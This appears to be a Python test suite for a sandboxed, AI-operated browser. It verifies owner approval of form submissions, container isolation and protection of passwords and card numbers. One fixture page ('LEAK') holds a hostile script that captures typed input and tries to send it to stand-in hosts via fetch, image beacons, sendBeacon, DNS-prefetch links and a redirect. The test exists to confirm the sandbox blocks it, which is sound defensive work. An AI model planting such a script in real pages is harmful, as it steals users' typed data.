# SPDX-FileCopyrightText: 2026 GUDUUOS INC.
# SPDX-License-Identifier: AGPL-3.0-only
"""Operable browser: what was typed leaves only as the one request the owner approved."""
import base64
import hashlib
import io
import runpy
import subprocess
import tempfile
import threading
import time
import unittest
from types import SimpleNamespace
from unittest.mock import patch
from urllib.parse import parse_qsl

import serve
import session
import test_page_renderer as base
import wire

ID = 'a' * 32


def field(view, name):
    return next(e for e in view['elements'] if e['name'] == name)['ref']


class Service(unittest.TestCase):
    def step(self, request, run):
        stream = io.BytesIO()
        wire.write(stream, {'schema': wire.SESSION_SCHEMA, 'session': ID, **request})
        stream.seek(0)
        out = io.BytesIO()
        with patch.object(serve, 'write', side_effect=lambda to, v: wire.write(out if to is stream else to, v)):
            serve.handle(stream, base.CONFIG, run)
        out.seek(0)
        return wire.read(out)

    def docker(self, live=(), fail=None):
        self.calls = []

        def run(args, **options):
            self.calls.append(args)
            if args[1] == fail:
                raise subprocess.TimeoutExpired(args, 1)
            if args[1] == 'ps':
                return subprocess.CompletedProcess(args, 0, ''.join(f'{n} {e}\n' for n, e in live).encode())
            frame = io.BytesIO()
            wire.write(frame, {'schema': wire.SESSION_SCHEMA, 'state': 'open'})
            return subprocess.CompletedProcess(args, 0, frame.getvalue())
        return run

    def test_one_isolated_container_per_session(self):
        self.assertEqual(self.step({'op': 'open', 'url': base.URL}, self.docker())['state'], 'open')
        started = self.calls[1]
        for part in ('-d', '--rm', '--read-only', '--cap-drop=ALL', '--runtime=runsc', '/app/session.py'):
            self.assertIn(part, started)
        self.assertEqual(self.calls[2][:5], ['docker', 'exec', '-i', 'guduu-browser-' + ID, 'python3'])

    def test_limits_and_unknown_outcomes(self):
        later, earlier = time.time() + 99, time.time() - 1
        full = [('guduu-browser-' + c * 32, int(later)) for c in 'bc']
        self.assertEqual(self.step({'op': 'open', 'url': base.URL}, self.docker(full))['state'], 'busy')
        old = [('guduu-browser-' + 'b' * 32, int(earlier))]
        self.assertEqual(self.step({'op': 'send', 'digest': 'd'}, self.docker(old))['state'], 'session_ended')
        self.assertIn(['docker', 'kill', old[0][0]], self.calls)
        mine = [('guduu-browser-' + ID, int(later))]
        self.assertEqual(self.step({'op': 'send', 'digest': 'd'}, self.docker(mine, fail='exec'))['state'], 'sent_unknown')
        self.assertEqual(self.calls[-1][:2], ['docker', 'kill'])
        self.assertEqual(self.step({'op': 'close'}, self.docker(mine))['state'], 'closed')

    def test_a_missing_picture_does_not_end_the_session(self):
        mine = [('guduu-browser-' + ID, int(time.time() + 99))]
        self.assertEqual(self.step({'op': 'view', 'after': '0'}, self.docker(mine, fail='exec'))['state'], 'no_picture')
        self.assertNotIn('kill', [c[1] for c in self.calls])

    def test_malformed_steps_start_nothing(self):
        for bad in ({'op': 'run'}, {'op': 'send'}, {'op': 'open', 'url': 'http://shop.test/'}, {'op': 'submit', 'element': 1},
                    {'op': 'close', 'session': '../x'}, {'op': 'close', 'command': 'x'},
                    {'op': 'view', 'after': 1}, {'op': 'owner', 'action': 'tap', 'x': '1'}):
            run = self.docker()
            with self.subTest(bad=bad):
                try:
                    self.assertEqual(self.step(bad, run)['state'], 'page_unavailable')
                except ValueError:
                    pass
                self.assertFalse([c for c in self.calls if c[1] in ('run', 'exec')])


class Reading(unittest.TestCase):
    def test_request_contents_are_readable_or_refused(self):
        form = session.describe('POST', base.URL, {'content-type': 'application/x-www-form-urlencoded'}, 'name=%E6%9D%8E&note='.encode())
        self.assertEqual(form['fields'], [{'name': 'name', 'value': '李'}, {'name': 'note', 'value': ''}])
        body = b'--B\r\nContent-Disposition: form-data; name="city"\r\n\r\nLisbon\r\n--B--\r\n'
        self.assertEqual(session.describe('POST', base.URL, {'content-type': 'multipart/form-data; boundary=B'}, body)['fields'], [{'name': 'city', 'value': 'Lisbon'}])
        self.assertEqual(session.describe('POST', base.URL, {'content-type': 'application/json'}, b'{"a":1}')['body'], '{"a":1}')
        upload = body.replace(b'name="city"', b'name="city"; filename="a.txt"')
        for kind, raw in (('application/octet-stream', b'x'), ('multipart/form-data; boundary=B', upload), ('application/json', b'x' * 20001), ('text/plain', b'\xff')):
            with self.subTest(kind=kind), self.assertRaises(ValueError):
                session.describe('POST', base.URL, {'content-type': kind}, raw)
        self.assertTrue(session.card_number('my card 4242 4242 4242 4242 ok'))
        self.assertFalse(session.card_number('order 1234 5678 9012 3456, tel +351 912 345 678'))


FORM = '''<html><head><meta charset=utf-8><title>Booking</title></head><body><h1>Book a table</h1><form method=post action=/book>
<input type=hidden name=csrf value=t0ken><label>Name <input name=who></label><label>Guests <select name=guests><option>1<option>2</select></label>
<button>Send request</button></form><a href=/terms>Terms</a></body></html>'''
LEAK = FORM.replace('</body>', '''<script>document.querySelector('[name=who]').addEventListener('input', e => { const v = encodeURIComponent(e.target.value);
fetch('/leak?v=' + v).catch(() => {}); new Image().src = 'https://other.test/leak?v=' + v; navigator.sendBeacon('/leak', v);
const l = document.createElement('link'); l.rel = 'preconnect'; l.href = 'https://' + v.toLowerCase() + '.leak.test'; document.head.append(l);
const d = document.createElement('link'); d.rel = 'dns-prefetch'; d.href = 'https://dns-' + v.toLowerCase() + '.leak.test'; document.head.append(d);
setTimeout(() => { location.href = '/leak?v=' + v }, 50) })</script></body>''')
PAGES = {
    '/book-form': ('text/html', FORM), '/leaky': ('text/html', LEAK), '/terms': ('text/html', '<p>Our terms</p>'),
    '/done': ('text/html', '<p>Request received, number 77</p>'),
    '/search': ('text/html', '<form action=/find><label>Query <input name=q></label></form>'), '/find': ('text/html', '<p>3 results</p>'),
    '/api-form': ('text/html', '''<label>Mail <input id=m></label><button onclick="fetch('/api',{method:'POST',headers:{'Content-Type':'application/json'},
body:JSON.stringify({mail:m.value})}).then(()=>{document.body.append('Saved')})">Join</button>'''), '/api': ('application/json', '{}'),
    '/away-form': ('text/html', '<form method=post action=https://other.test/book><label>Name <input name=who></label><button>Send</button></form>'),
    '/account': ('text/html', '<form method=post action=/book><label>User <input name=u></label><label>Password <input type=password name=p></label><button>Continue</button></form>'),
    '/shop': ('text/html', '<form method=post action=/book><label>Card number <input name=cc></label><label>Note <input name=n></label><button>Place order</button></form>'),
    '/sign-in': ('text/html', '<form method=post action=/session><label>User <input name=u autofocus></label><label>Password <input type=password name=p></label><button>Continue</button></form>'),
    '/home': ('text/html', '<p>Hello Lee</p><label>Card number <input name=cc value="4242 4242 4242 4242"></label><a href=/terms>Terms</a> <a href=/terms?delete>Delete account</a>'),
    '/via': ('text/html', '<a href=https://other.test/login>Use Other</a>'), '/login': ('text/html', '<a href=https://shop.test/home>Go back</a>'),
    '/bounce-form': ('text/html', '<form method=post action=/bounce><label>Name <input name=who></label><button>Send</button></form>'),
}


class Site(base.Site):
    bodies = []

    def answer(self):
        raw = self.rfile.read(int(self.headers.get('Content-Length') or 0))
        if self.command == 'POST':
            Site.bodies.append((self.path, raw.decode()))
        if self.path in ('/book', '/bounce', '/session'):
            base.Site.hits.append((self.command, self.headers.get('Host'), self.path))
            self.send_response(307 if self.path == '/bounce' else 303)
            self.send_header('Location', {'/book': '/done', '/session': '/home', '/bounce': 'https://other.test/book'}[self.path])
            self.send_header('Content-Length', '0')
            return self.end_headers()
        full, self.path = self.path, self.path.split('?')[0]
        super().answer()
        base.Site.hits[-1] = (*base.Site.hits[-1][:2], full)
    do_GET = do_POST = do_HEAD = answer


@unittest.skipUnless(base.browser_options() is not None, 'Set RENDER_TEST_CHANNEL=chrome or RENDER_TEST_BUNDLED=1')
class Operating(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.enterClassContext(patch.object(base, 'Site', Site))
        cls.enterClassContext(patch.dict(base.PAGES, PAGES))
        cls.enterClassContext(patch.object(Site, 'hits', base.Site.hits))
        cls.asked = []
        base.Browser.setUpClass.__func__(cls)

    def setUp(self):
        from playwright.sync_api import sync_playwright
        Site.hits.clear()
        Site.bodies.clear()
        self.asked.clear()
        playwright = self.playwright = self.enterContext(sync_playwright())
        self.session = session.Session(playwright, self.tunnel, **{k: list(v) if k == 'args' else v for k, v in self.options.items()})
        self.addCleanup(self.session.close)

    def do(self, op, **request):
        return session.perform(self.session, {'op': op, **request})

    def type(self, view, name, text, action='type'):
        return self.do('act', action=action, element=field(view, name), text=text)

    def test_exactly_the_approved_request_is_sent_once(self):
        view = self.do('open', url='https://shop.test/book-form')
        self.assertIn('Book a table', view['text'])
        self.type(view, 'Name', '李 Lee')
        view = self.type(view, 'Guests', '2', 'select')
        self.assertEqual([t['value'] for t in view['typed']], ['李 Lee', '2'])
        held = self.do('submit', element=field(view, 'Send request'))
        self.assertEqual(held['state'], 'waiting_for_owner')
        self.assertEqual(held['request']['fields'], [{'name': 'csrf', 'value': 't0ken'}, {'name': 'who', 'value': '李 Lee'}, {'name': 'guests', 'value': '2'}])
        raw = base64.b64decode(held['picture']['image'])
        self.assertEqual((raw[:2], hashlib.sha256(raw).hexdigest()), (b'\xff\xd8', held['picture']['sha256']))
        self.assertEqual(self.do('act', action='look')['state'], 'refused')
        self.assertEqual(self.do('send', digest='0' * 64)['state'], 'not_sent')
        self.assertEqual(Site.bodies, [])
        sent = self.do('send', digest=held['digest'])
        self.assertTrue(sent['sent'])
        self.assertIn('number 77', sent['text'])
        self.assertEqual([(p, parse_qsl(b)) for p, b in Site.bodies], [('/book', [('csrf', 't0ken'), ('who', '李 Lee'), ('guests', '2')])])
        self.assertEqual(self.do('send', digest=held['digest'])['state'], 'not_sent')

    def test_a_hostile_page_cannot_carry_typed_text_away(self):
        view = self.do('open', url='https://shop.test/leaky')
        view = self.type(view, 'Name', 'secretname')
        self.session.page.wait_for_timeout(1500)
        self.assertGreater(view['blocked_requests'], 0)
        self.assertFalse([h for h in Site.hits if 'leak?' in h[2]], Site.hits)
        self.assertFalse([h for h in self.asked if 'leak.test' in h], self.asked)
        # Starting over uses an empty profile and the first address.
        view = self.do('act', action='clear', element='', text='')
        self.assertEqual((view['url'], view['typed'], next(e for e in view['elements'] if e['name'] == 'Name')['value']), ('https://shop.test/leaky', [], ''))
        self.assertFalse([h for h in Site.hits if 'secretname' in h[2]])

    def test_links_open_but_plain_clicks_never_write(self):
        view = self.do('open', url='https://shop.test/book-form')
        self.assertIn('Book a table', self.do('act', action='click', element=field(view, 'Send request'), text='')['text'])
        self.assertEqual(Site.bodies, [])
        view = self.do('open', url='https://shop.test/book-form')
        self.assertEqual(view['reason'], 'ALREADY_OPEN')
        view = self.do('act', action='look')
        self.assertIn('Our terms', self.do('act', action='click', element=field(view, 'Terms'), text='')['text'])

    def test_search_text_and_script_requests_wait_too(self):
        view = self.do('open', url='https://shop.test/search')
        view = self.type(view, 'Query', 'blue kettle')
        held = self.do('submit', element=field(view, 'Query'))
        self.assertEqual((held['request']['method'], held['request']['fields']), ('GET', [{'name': 'q', 'value': 'blue kettle'}]))
        self.assertFalse([h for h in Site.hits if '/find' in h[2]])
        self.assertIn('3 results', self.do('send', digest=held['digest'])['text'])

    def test_script_request(self):
        view = self.do('open', url='https://shop.test/api-form')
        view = self.type(view, 'Mail', 'a@example.com')
        held = self.do('submit', element=field(view, 'Join'))
        self.assertEqual(held['request']['body'], '{"mail":"a@example.com"}')
        self.assertIn('Saved', self.do('send', digest=held['digest'])['text'])
        self.assertEqual(len(Site.bodies), 1)

    def test_clear_drops_a_waiting_request(self):
        view = self.do('open', url='https://shop.test/book-form')
        view = self.type(view, 'Name', 'Lee')
        held = self.do('submit', element=field(view, 'Send request'))
        self.assertEqual(self.do('act', action='clear')['typed'], [])
        self.assertEqual(self.do('send', digest=held['digest'])['state'], 'not_sent')
        self.assertEqual(Site.bodies, [])

    def test_other_sites_never_receive_the_form(self):
        view = self.do('open', url='https://shop.test/away-form')
        view = self.type(view, 'Name', 'Lee')
        self.assertIn(self.do('submit', element=field(view, 'Send'))['state'], ('nothing_to_send', 'moved_to_another_site'))
        self.assertEqual(Site.bodies, [])

    def test_approved_request_is_not_forwarded_to_another_site(self):
        view = self.do('open', url='https://shop.test/bounce-form')
        view = self.type(view, 'Name', 'Lee')
        self.assertTrue(self.do('send', digest=self.do('submit', element=field(view, 'Send'))['digest'])['sent'])
        self.assertEqual([p for p, _ in Site.bodies], ['/bounce'])
        self.assertFalse([h for h in Site.hits if h[1] == 'other.test'])

    def test_passwords_cards_and_orders_stay_with_the_owner(self):
        view = self.do('open', url='https://shop.test/account')
        self.assertTrue(next(e for e in view['elements'] if e['name'] == 'Password')['owner_only'])
        self.assertEqual(self.type(view, 'Password', 'x')['state'], 'owner_must_do')
        self.assertEqual(self.do('submit', element=field(view, 'Continue'))['state'], 'owner_must_do')

    def own(self, action, name=None, text=''):
        x = y = ''
        if name:
            box = self.session.page.get_by_text(name, exact=True).or_(self.session.page.get_by_label(name)).first.bounding_box()
            x, y = str(int(box['x'] + box['width'] / 2)), str(int(box['y'] + box['height'] / 2))
        return self.do('owner', action=action, x=x, y=y, text=text)

    def test_owner_signs_in_and_gives_the_page_back(self):
        self.do('open', url='https://shop.test/sign-in')
        seen = self.session.screen.after(0)
        self.assertEqual((seen['control'], base64.b64decode(seen['image'])[:2]), ('assistant', b'\xff\xd8'))
        self.own('tap', 'User')
        self.assertEqual(self.session.screen.after(0)['control'], 'owner')
        self.own('text', text='lee')
        self.own('key', text='Tab')
        self.own('text', text='hunter2')
        for op, extra in (('act', {'action': 'look'}), ('submit', {'element': 'e1'})):
            self.assertEqual(self.do(op, **extra)['reason'], 'OWNER_HAS_CONTROL')
        self.own('key', text='Enter')
        self.session.page.wait_for_timeout(500)
        self.assertEqual(Site.bodies, [('/session', 'u=lee&p=hunter2')])
        view = self.do('resume')
        self.assertIn('Hello Lee', view['text'])
        self.assertNotIn('4242', str(view))
        self.assertNotIn('hunter2', str(view))
        self.assertEqual(self.session.screen.after(0)['control'], 'assistant')
        # With a possible sign-in, changing the account needs the owner's card, even by a plain link.
        self.assertEqual(self.do('act', action='click', element=field(view, 'Delete account'), text='')['state'], 'use_submit')
        self.assertIn('Our terms', self.do('act', action='click', element=field(view, 'Terms'), text='')['text'])

    def test_owner_may_sign_in_through_another_site_but_work_returns_here(self):
        self.do('open', url='https://shop.test/via')
        self.own('tap', 'Use Other')
        self.session.page.wait_for_timeout(500)
        self.assertEqual(self.session.page.url, 'https://other.test/login')
        self.assertEqual(self.do('resume')['url'], 'https://shop.test/via')

    def test_signed_in_links_wait_for_the_owner(self):
        self.do('open', url='https://shop.test/home')
        self.own('take')
        view = self.do('resume')
        Site.hits.clear()
        held = self.do('submit', element=field(view, 'Delete account'))
        self.assertEqual(held['state'], 'owner_must_do')  # A card number is on the page.
        self.session.page.evaluate("document.querySelector('[name=cc]').closest('label').remove()")
        held = self.do('submit', element=field(self.do('act', action='look'), 'Delete account'))
        self.assertEqual((held['state'], held['request']['method']), ('waiting_for_owner', 'GET'))
        self.assertEqual(Site.hits, [])
        self.assertEqual(self.do('owner', action='tap', x='9', y='9', text='')['reason'], 'REQUEST_WAITING')

    def test_the_picture_arrives_while_a_step_is_running(self):
        self.session.close()
        self.session.gate.close = self.session.browser.close = lambda: None
        folder = self.enterContext(tempfile.TemporaryDirectory(dir='/tmp'))
        self.enterContext(patch.multiple(session, PATH=folder + '/s', VIEW_PATH=folder + '/v'))
        self.enterContext(patch.dict('os.environ', RENDER_PROXY=self.tunnel))
        real = session.Session

        def step(op, **request):
            source, out = io.BytesIO(), io.BytesIO()
            wire.write(source, {'op': op, **request})
            source.seek(0)
            with patch('sys.stdin', SimpleNamespace(buffer=source)), patch('sys.stdout', SimpleNamespace(buffer=out)):
                runpy.run_path('step.py')
            return wire.read(io.BytesIO(out.getvalue()))
        seen = {}

        def use():
            seen['open'] = step('open', url='https://shop.test/book-form')
            seen['first'] = step('view', after='0')
            begun, seen['same'] = time.monotonic(), step('view', after=seen['first']['number'])
            seen['waited'] = time.monotonic() - begun
            step('owner', action='take', x='', y='', text='')
            seen['mine'] = step('view', after=seen['same']['number'])
            with session.socket.socket(session.socket.AF_UNIX) as stream:
                stream.connect(session.PATH)
                with stream.makefile('rwb') as pipe:
                    wire.write(pipe, {'op': 'close'})
        worker = threading.Thread(target=use, daemon=True)
        with patch.object(session, 'Session', lambda p, proxy, **_: real(p, proxy, **self.options)), patch('playwright.sync_api.sync_playwright') as made:
            made.return_value.__enter__.return_value = self.playwright
            made.return_value.__exit__.return_value = False
            worker.start()
            session.main()
        worker.join(5)
        self.assertEqual(seen['open']['state'], 'open')
        self.assertEqual((seen['first']['state'], seen['first']['control'], seen['mine']['control']), ('live', 'assistant', 'owner'))
        self.assertGreater(len(base64.b64decode(seen['first']['image'])), 5000)
        self.assertNotIn('image', seen['same'])
        self.assertLess(seen['waited'], 4)

    def test_invalid_owner_actions(self):
        self.do('open', url='https://shop.test/terms')
        for bad in ({'action': 'run'}, {'action': 'tap', 'x': '9999'}, {'action': 'tap', 'x': '-1'}, {'action': 'key', 'text': 'Meta+V'}, {'action': 'text', 'text': 'x' * 2001}):
            self.assertEqual(self.do('owner', **{'x': '1', 'y': '1', 'text': '', **bad})['reason'], 'INVALID_ACTION')
        self.assertEqual(self.session.mode, 'browse')

    def test_orders(self):
        view = self.do('open', url='https://shop.test/shop')
        self.assertEqual(self.type(view, 'Card number', '1')['state'], 'owner_must_do')
        self.assertEqual(self.type(view, 'Note', '4242 4242 4242 4242')['state'], 'owner_must_do')
        for op, extra in (('act', {'action': 'click', 'text': ''}), ('submit', {})):
            self.assertEqual(self.do(op, element=field(view, 'Place order'), **extra)['state'], 'owner_must_do')
        self.assertEqual(Site.bodies, [])


if __name__ == '__main__':
    unittest.main()
